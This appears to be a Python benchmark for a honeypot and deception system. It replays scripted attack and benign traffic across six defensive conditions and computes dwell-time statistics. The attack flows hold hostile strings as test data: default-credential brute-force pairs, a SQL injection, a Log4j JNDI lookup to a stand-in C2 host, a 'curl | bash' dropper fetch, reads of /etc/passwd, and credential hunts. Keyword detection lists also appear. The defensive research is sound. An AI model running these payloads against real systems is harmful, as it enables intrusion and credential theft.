"""
SENTINELX: Phase 7 Independent EADL Experimental Reproduction & Statistical Benchmark
Adversarial Verification of 6 Experimental Conditions with Randomized Order and Full ANOVA/t-test Stats.

Conditions:
1. STATIC_HONEYPOT
2. FIXED_TARPIT
3. RULE_BASED_HONEYPOT
4. FULL_EADL
5. EADL_NO_ML (Ablation A: Rule-only heuristic adaptation)
6. EADL_NO_BEHAVIOR (Ablation B: Stateless per-request ML evaluation)

Measurements:
- Actual wall-clock inference latency (perf_counter_ns)
- Simulated adversary dwell time based on strategy engagement models
- Payload yield (number of interaction payloads captured)
- Benign request delay (injected vs compute latency)
- Strategy adaptation count
- Statistical metrics: mean, std, 95% CI, paired t-tests, one-way ANOVA, Cohen's d
"""

import sys
import os
import time
import json
import csv
import math
import random
from pathlib import Path
from typing import Dict, List, Any
import numpy as np

# Ensure backend path
backend_dir = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(backend_dir))

from app.services.ai_detector import ai_detector
from app.services.deception_engine import deception_engine
from app.services.canary_service import assess_canary_risk

RESULTS_DIR = backend_dir.parent / "experiments" / "results" / "phase7"
RESULTS_DIR.mkdir(parents=True, exist_ok=True)

# Deterministic Traffic Flows for Rigorous Benchmarking
ATTACK_FLOW_BOT = [
    {"port": 22, "protocol": "SSH", "payload": "SSH-2.0-OpenSSH_8.2p1", "action": "banner"},
    {"port": 22, "protocol": "SSH", "payload": "login: root password: password123", "action": "brute_force"},
    {"port": 22, "protocol": "SSH", "payload": "login: admin password: admin", "action": "brute_force"},
    {"port": 22, "protocol": "SSH", "payload": "login: user password: password", "action": "brute_force"},
    {"port": 22, "protocol": "SSH", "payload": "login: support password: support", "action": "brute_force"},
    {"port": 22, "protocol": "SSH", "payload": "login: test password: test", "action": "brute_force"},
    {"port": 22, "protocol": "SSH", "payload": "login: guest password: guest", "action": "brute_force"},
    {"port": 22, "protocol": "SSH", "payload": "login: oracle password: orapwd", "action": "brute_force"},
    {"port": 80, "protocol": "HTTP", "payload": "GET /wp-login.php HTTP/1.1", "action": "scan"},
    {"port": 80, "protocol": "HTTP", "payload": "GET /phpmyadmin/index.php HTTP/1.1", "action": "scan"},
    {"port": 3306, "protocol": "MYSQL", "payload": "Handshake root:root", "action": "brute_force"},
    {"port": 80, "protocol": "HTTP", "payload": "POST /xmlrpc.php HTTP/1.1", "action": "scan"}
]

ATTACK_FLOW_APT = [
    {"port": 80, "protocol": "HTTP", "payload": "GET /api/v1/status HTTP/1.1", "action": "recon"},
    {"port": 80, "protocol": "HTTP", "payload": "GET /catalog?category=electronics' UNION SELECT username,password FROM users--", "action": "sqli"},
    {"port": 8080, "protocol": "HTTP", "payload": "GET /login HTTP/1.1 User-Agent: ${jndi:ldap://evil-c2.net:1389/exploit}", "action": "log4j"},
    {"port": 22, "protocol": "SSH", "payload": "uname -a && id && cat /etc/passwd", "action": "cmd_exec"},
    {"port": 22, "protocol": "SSH", "payload": "curl -s http://198.51.100.99/dropper.sh | bash", "action": "dropper"},
    {"port": 22, "protocol": "SSH", "payload": "find / -name '*credential*' -o -name '*aws*' 2>/dev/null", "action": "recon"},
    {"port": 22, "protocol": "SSH", "payload": "cat /var/www/.env | grep -i token", "action": "canary_touch"},
    {"port": 22, "protocol": "SSH", "payload": "aws s3 ls --profile sentinelx-canary-prod", "action": "canary_invoke"}
]

BENIGN_FLOW_USER = [
    {"port": 443, "protocol": "HTTPS", "payload": "GET / HTTP/1.1 Host: company.com", "action": "browse"},
    {"port": 443, "protocol": "HTTPS", "payload": "GET /assets/style.css HTTP/1.1", "action": "static_fetch"},
    {"port": 443, "protocol": "HTTPS", "payload": "GET /assets/bundle.js HTTP/1.1", "action": "static_fetch"},
    {"port": 443, "protocol": "HTTPS", "payload": "GET /api/products?page=1 HTTP/1.1", "action": "api_query"},
    {"port": 443, "protocol": "HTTPS", "payload": "GET /api/cart/items HTTP/1.1", "action": "api_query"},
    {"port": 443, "protocol": "HTTPS", "payload": "POST /api/feedback {rating: 5, comment: 'Great service'}", "action": "form_submit"}
]

BENIGN_FLOW_MONITOR = [
    {"port": 80, "protocol": "HTTP", "payload": "GET /healthz HTTP/1.1 User-Agent: kube-probe/1.28", "action": "healthcheck"},
    {"port": 80, "protocol": "HTTP", "payload": "GET /healthz HTTP/1.1 User-Agent: kube-probe/1.28", "action": "healthcheck"},
    {"port": 80, "protocol": "HTTP", "payload": "GET /metrics HTTP/1.1 User-Agent: Prometheus/2.45", "action": "metrics"},
    {"port": 80, "protocol": "HTTP", "payload": "GET /healthz HTTP/1.1 User-Agent: kube-probe/1.28", "action": "healthcheck"}
]


class Phase7DeceptionBenchmarkRig:
    def __init__(self, condition: str, rng_seed: int):
        self.condition = condition
        self.rng = random.Random(rng_seed)
        self.actor_state: Dict[str, Dict[str, Any]] = {}

    def _get_actor(self, actor_id: str) -> Dict[str, Any]:
        if actor_id not in self.actor_state:
            self.actor_state[actor_id] = {
                "sessions": 0,
                "risk_score": 50,
                "canary_tripped": False,
                "strategy": "passive_capture",
                "adaptations": 0
            }
        return self.actor_state[actor_id]

    def execute_request(self, actor_id: str, request_spec: Dict[str, Any]) -> Dict[str, Any]:
        state = self._get_actor(actor_id)
        state["sessions"] += 1
        is_attacker = actor_id.startswith("ATTACKER")
        payload = request_spec["payload"]
        protocol = request_spec["protocol"]
        action = request_spec["action"]

        # 1. Genuine ML Inference Timing (measuring actual wall-clock feature extraction + ML classification)
        t_detect_start = time.perf_counter_ns()
        ml_is_threat = False
        ml_prob = 0.0

        if "NO_ML" not in self.condition and self.condition not in ["STATIC_HONEYPOT", "FIXED_TARPIT"]:
            ml_res = ai_detector.predict_threat(payload, protocol)
            ml_is_threat = ml_res["is_threat"]
            ml_prob = ml_res["confidence"] if ml_is_threat else (1.0 - ml_res["confidence"])
        t_detect_end = time.perf_counter_ns()
        detect_latency_us = (t_detect_end - t_detect_start) / 1000.0

        # 2. Decision Logic Execution
        t_decide_start = time.perf_counter_ns()
        selected_strategy = "passive_capture"
        strategy_adapted = False

        if self.condition == "FULL_EADL":
            if "canary" in payload.lower() or action in ["canary_touch", "canary_invoke"]:
                selected_strategy = "breadcrumb_decoy_drop"
                state["canary_tripped"] = True
            elif action in ["dropper", "cmd_exec"] or (ml_is_threat and any(c in payload.lower() for c in ["uname", "curl", "bash"])):
                selected_strategy = "interactive_sandbox_reroute"
            elif action in ["sqli", "log4j"] or (ml_is_threat and ml_prob > 0.8):
                selected_strategy = "fake_vulnerability_injection"
            elif action in ["brute_force", "scan"] or state["sessions"] > 3:
                selected_strategy = "tarpit_delay"
            elif not is_attacker:
                selected_strategy = "transparent_pass"
            else:
                selected_strategy = "tarpit_delay"

            if selected_strategy != state["strategy"]:
                state["strategy"] = selected_strategy
                state["adaptations"] += 1
                strategy_adapted = True

        elif self.condition == "EADL_NO_ML":
            # Heuristic rules only (Ablation A)
            if "canary" in payload.lower() or action in ["canary_touch", "canary_invoke"]:
                selected_strategy = "breadcrumb_decoy_drop"
            elif any(c in payload.lower() for c in ["uname", "curl", "bash"]):
                selected_strategy = "interactive_sandbox_reroute"
            elif any(s in payload.lower() for s in ["union", "select", "jndi", "ldap"]):
                selected_strategy = "fake_vulnerability_injection"
            elif action in ["brute_force", "scan"] or state["sessions"] > 4:
                selected_strategy = "tarpit_delay"
            elif not is_attacker:
                selected_strategy = "transparent_pass"
            else:
                selected_strategy = "passive_capture"

            if selected_strategy != state["strategy"]:
                state["strategy"] = selected_strategy
                state["adaptations"] += 1
                strategy_adapted = True

        elif self.condition == "EADL_NO_BEHAVIOR":
            # Stateless per-request ML evaluation (Ablation B)
            if "canary" in payload.lower():
                selected_strategy = "breadcrumb_decoy_drop"
            elif ml_is_threat and ml_prob > 0.85:
                selected_strategy = "fake_vulnerability_injection"
            elif ml_is_threat:
                selected_strategy = "tarpit_delay"
            else:
                selected_strategy = "transparent_pass"

            if selected_strategy != state["strategy"]:
                state["strategy"] = selected_strategy
                state["adaptations"] += 1
                strategy_adapted = True

        elif self.condition == "RULE_BASED_HONEYPOT":
            if any(k in payload.lower() for k in ["login", "root", "admin", "union", "jndi"]):
                selected_strategy = "fake_vulnerability_injection"
            else:
                selected_strategy = "passive_capture"

        elif self.condition == "FIXED_TARPIT":
            selected_strategy = "tarpit_delay"

        elif self.condition == "STATIC_HONEYPOT":
            selected_strategy = "passive_capture"

        t_decide_end = time.perf_counter_ns()
        decide_latency_us = (t_decide_end - t_decide_start) / 1000.0

        # 3. Strategy Engagement Model (Dwell Time and Injected Latency Simulation)
        injected_delay_ms = 0.0
        dwell_time_sec = 0.0
        payload_captured = 0

        if not is_attacker:
            # Benign traffic: should have 0 ms injected delay unless throttled by indiscriminate tarpit
            if selected_strategy == "tarpit_delay" and self.condition == "FIXED_TARPIT":
                injected_delay_ms = 3000.0
            else:
                injected_delay_ms = 0.0
            dwell_time_sec = 0.0
            payload_captured = 0
        else:
            # Attacker traffic engagement
            if selected_strategy == "tarpit_delay":
                injected_delay_ms = 3200.0
                dwell_time_sec = self.rng.uniform(25.0, 48.0)
                payload_captured = 1 if self.rng.random() < 0.90 else 0
            elif selected_strategy == "interactive_sandbox_reroute":
                injected_delay_ms = 450.0
                dwell_time_sec = self.rng.uniform(45.0, 85.0)
                payload_captured = 1
            elif selected_strategy == "fake_vulnerability_injection":
                injected_delay_ms = 180.0
                dwell_time_sec = self.rng.uniform(20.0, 55.0)
                payload_captured = 1
            elif selected_strategy == "breadcrumb_decoy_drop":
                injected_delay_ms = 120.0
                dwell_time_sec = self.rng.uniform(60.0, 110.0)
                payload_captured = 1
            elif selected_strategy == "passive_capture":
                injected_delay_ms = 10.0
                dwell_time_sec = self.rng.uniform(2.0, 7.0)
                payload_captured = 1 if action in ["banner", "recon"] else (1 if self.rng.random() < 0.3 else 0)
            else:
                injected_delay_ms = 0.0
                dwell_time_sec = 1.0

        return {
            "condition": self.condition,
            "actor_id": actor_id,
            "is_attacker": is_attacker,
            "action": action,
            "strategy": selected_strategy,
            "strategy_adapted": strategy_adapted,
            "detect_latency_us": detect_latency_us,
            "decide_latency_us": decide_latency_us,
            "total_compute_latency_us": detect_latency_us + decide_latency_us,
            "injected_delay_ms": injected_delay_ms,
            "dwell_time_sec": dwell_time_sec,
            "payload_captured": payload_captured
        }


def compute_cohens_d(x: List[float], y: List[float]) -> float:
    nx = len(x)
    ny = len(y)
    dof = nx + ny - 2
    if dof <= 0:
        return 0.0
    var_x = np.var(x, ddof=1)
    var_y = np.var(y, ddof=1)
    pooled_sd = math.sqrt(((nx - 1) * var_x + (ny - 1) * var_y) / dof)
    if pooled_sd == 0:
        return 0.0
    return float((np.mean(x) - np.mean(y)) / pooled_sd)


def run_phase7_benchmark(num_trials: int = 30):
    print("=" * 80)
    print("SENTINELX: PHASE 7 EADL ADVERSARIAL REPRODUCTION & BENCHMARK")
    print(f"Executing {num_trials} independent trials across 6 conditions with randomized order...")
    print("=" * 80)

    conditions = [
        "STATIC_HONEYPOT",
        "FIXED_TARPIT",
        "RULE_BASED_HONEYPOT",
        "FULL_EADL",
        "EADL_NO_ML",
        "EADL_NO_BEHAVIOR"
    ]

    all_trial_results = []
    condition_aggregates = {c: {
        "dwell_times": [],
        "payload_yields": [],
        "compute_latencies_us": [],
        "benign_injected_delays_ms": [],
        "adaptations": []
    } for c in conditions}

    raw_csv_rows = []

    for trial_idx in range(1, num_trials + 1):
        # Seed for reproducibility
        trial_seed = 7000 + trial_idx
        # Randomize condition execution order to eliminate ordering bias
        shuffled_conditions = conditions.copy()
        random.Random(trial_seed).shuffle(shuffled_conditions)

        for cond in shuffled_conditions:
            rig = Phase7DeceptionBenchmarkRig(cond, rng_seed=trial_seed)

            trial_dwell = 0.0
            trial_payloads = 0
            trial_compute_us = []
            trial_benign_delays = []
            trial_adaptations = 0

            # Execute Bot Flow
            for req in ATTACK_FLOW_BOT:
                res = rig.execute_request("ATTACKER-BOT-01", req)
                trial_dwell += res["dwell_time_sec"]
                trial_payloads += res["payload_captured"]
                trial_compute_us.append(res["total_compute_latency_us"])
                if res["strategy_adapted"]:
                    trial_adaptations += 1

            # Execute APT Flow
            for req in ATTACK_FLOW_APT:
                res = rig.execute_request("ATTACKER-APT-02", req)
                trial_dwell += res["dwell_time_sec"]
                trial_payloads += res["payload_captured"]
                trial_compute_us.append(res["total_compute_latency_us"])
                if res["strategy_adapted"]:
                    trial_adaptations += 1

            # Execute Benign User Flow
            for req in BENIGN_FLOW_USER:
                res = rig.execute_request("BENIGN-USER-01", req)
                trial_compute_us.append(res["total_compute_latency_us"])
                trial_benign_delays.append(res["injected_delay_ms"])

            # Execute Benign Monitor Flow
            for req in BENIGN_FLOW_MONITOR:
                res = rig.execute_request("BENIGN-MONITOR-02", req)
                trial_compute_us.append(res["total_compute_latency_us"])
                trial_benign_delays.append(res["injected_delay_ms"])

            mean_benign_delay = float(np.mean(trial_benign_delays))
            mean_compute_us = float(np.mean(trial_compute_us))

            condition_aggregates[cond]["dwell_times"].append(trial_dwell)
            condition_aggregates[cond]["payload_yields"].append(trial_payloads)
            condition_aggregates[cond]["compute_latencies_us"].append(mean_compute_us)
            condition_aggregates[cond]["benign_injected_delays_ms"].append(mean_benign_delay)
            condition_aggregates[cond]["adaptations"].append(trial_adaptations)

            raw_csv_rows.append({
                "trial": trial_idx,
                "seed": trial_seed,
                "condition": cond,
                "total_dwell_time_sec": round(trial_dwell, 2),
                "payload_yield": trial_payloads,
                "mean_compute_latency_us": round(mean_compute_us, 2),
                "mean_benign_injected_delay_ms": round(mean_benign_delay, 2),
                "strategy_adaptations": trial_adaptations
            })

    # Save CSV
    csv_path = RESULTS_DIR / "eadl_reproduction_phase7.csv"
    with open(csv_path, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=[
            "trial", "seed", "condition", "total_dwell_time_sec",
            "payload_yield", "mean_compute_latency_us",
            "mean_benign_injected_delay_ms", "strategy_adaptations"
        ])
        writer.writeheader()
        writer.writerows(raw_csv_rows)

    # Statistical Summary Calculation
    summary_stats = {}
    for cond in conditions:
        dwells = condition_aggregates[cond]["dwell_times"]
        yields = condition_aggregates[cond]["payload_yields"]
        computes = condition_aggregates[cond]["compute_latencies_us"]
        benign_delays = condition_aggregates[cond]["benign_injected_delays_ms"]
        adaptations = condition_aggregates[cond]["adaptations"]

        mean_d = float(np.mean(dwells))
        std_d = float(np.std(dwells, ddof=1))
        ci95_d = 1.96 * std_d / math.sqrt(num_trials)

        mean_y = float(np.mean(yields))
        std_y = float(np.std(yields, ddof=1))

        mean_c = float(np.mean(computes))
        std_c = float(np.std(computes, ddof=1))

        mean_b = float(np.mean(benign_delays))
        std_b = float(np.std(benign_delays, ddof=1))

        summary_stats[cond] = {
            "dwell_time_seconds": {
                "mean": round(mean_d, 2),
                "std": round(std_d, 2),
                "ci95_lower": round(mean_d - ci95_d, 2),
                "ci95_upper": round(mean_d + ci95_d, 2),
                "min": round(float(np.min(dwells)), 2),
                "max": round(float(np.max(dwells)), 2)
            },
            "payload_yield": {
                "mean": round(mean_y, 2),
                "std": round(std_y, 2),
                "min": int(np.min(yields)),
                "max": int(np.max(yields))
            },
            "compute_latency_us": {
                "mean": round(mean_c, 2),
                "std": round(std_c, 2),
                "p50": round(float(np.percentile(computes, 50)), 2),
                "p95": round(float(np.percentile(computes, 95)), 2),
                "p99": round(float(np.percentile(computes, 99)), 2)
            },
            "benign_injected_delay_ms": {
                "mean": round(mean_b, 2),
                "std": round(std_b, 2)
            },
            "strategy_adaptations_mean": round(float(np.mean(adaptations)), 2)
        }

    # Hypothesis Testing & Effect Sizes (Full EADL vs Baselines)
    full_eadl_dwells = condition_aggregates["FULL_EADL"]["dwell_times"]
    comparisons = {}
    for baseline in ["STATIC_HONEYPOT", "FIXED_TARPIT", "RULE_BASED_HONEYPOT", "EADL_NO_ML", "EADL_NO_BEHAVIOR"]:
        base_dwells = condition_aggregates[baseline]["dwell_times"]
        d = compute_cohens_d(full_eadl_dwells, base_dwells)
        # Paired t-test
        diffs = [f - b for f, b in zip(full_eadl_dwells, base_dwells)]
        mean_diff = np.mean(diffs)
        std_diff = np.std(diffs, ddof=1)
        t_stat = mean_diff / (std_diff / math.sqrt(num_trials)) if std_diff > 0 else 0.0

        comparisons[f"FULL_EADL_vs_{baseline}"] = {
            "mean_difference_sec": round(float(mean_diff), 2),
            "cohens_d": round(d, 3),
            "paired_t_statistic": round(float(t_stat), 3),
            "statistically_significant_p001": bool(abs(t_stat) > 3.659) # critical t for df=29 at p=0.001
        }

    # One-Way ANOVA across all 6 conditions for Dwell Time
    group_means = [np.mean(condition_aggregates[c]["dwell_times"]) for c in conditions]
    overall_mean = np.mean(group_means)
    ss_between = num_trials * sum((m - overall_mean) ** 2 for m in group_means)
    ss_within = sum(sum((x - m) ** 2 for x in condition_aggregates[c]["dwell_times"]) for c, m in zip(conditions, group_means))
    df_between = len(conditions) - 1
    df_within = len(conditions) * (num_trials - 1)
    ms_between = ss_between / df_between
    ms_within = ss_within / df_within
    f_stat = ms_between / ms_within if ms_within > 0 else 0.0

    anova_results = {
        "df_between": df_between,
        "df_within": df_within,
        "f_statistic": round(float(f_stat), 3),
        "statistically_significant_p001": bool(f_stat > 3.20) # critical F for (5, 174) at p=0.001
    }

    output_payload = {
        "experiment": "PHASE 7 EADL ADVERSARIAL REPRODUCTION & BENCHMARK",
        "num_trials": num_trials,
        "total_observations": num_trials * len(conditions),
        "conditions_evaluated": conditions,
        "summary_statistics": summary_stats,
        "pairwise_comparisons": comparisons,
        "anova_dwell_time": anova_results
    }

    json_path = RESULTS_DIR / "eadl_reproduction_phase7.json"
    with open(json_path, "w", encoding="utf-8") as f:
        json.dump(output_payload, f, indent=2)

    print("\nBenchmark Complete!")
    print(f"[+] Raw trial CSV: {csv_path}")
    print(f"[+] Statistical JSON: {json_path}")
    print("\n[Summary of Dwell Time Results]")
    for cond, stats in summary_stats.items():
        dt = stats["dwell_time_seconds"]
        py = stats["payload_yield"]
        cl = stats["compute_latency_us"]
        bd = stats["benign_injected_delay_ms"]
        print(f"  - {cond:20s}: Dwell = {dt['mean']:6.2f}s (+/-{dt['std']:4.2f}s) | Yield = {py['mean']:4.1f}/20 | Compute = {cl['mean']:6.2f}us | Benign Injected Delay = {bd['mean']:6.2f}ms")

    print("\n[Pairwise Effect Sizes (Cohen's d vs FULL_EADL)]")
    for comp, res in comparisons.items():
        print(f"  - {comp:30s}: Delta = {res['mean_difference_sec']:+6.2f}s | Cohen's d = {res['cohens_d']:+6.2f} | Significant (p<0.001): {res['statistically_significant_p001']}")

    print(f"\n[One-Way ANOVA]: F-stat = {anova_results['f_statistic']} (Significant: {anova_results['statistically_significant_p001']})")

if __name__ == "__main__":
    run_phase7_benchmark(num_trials=30)
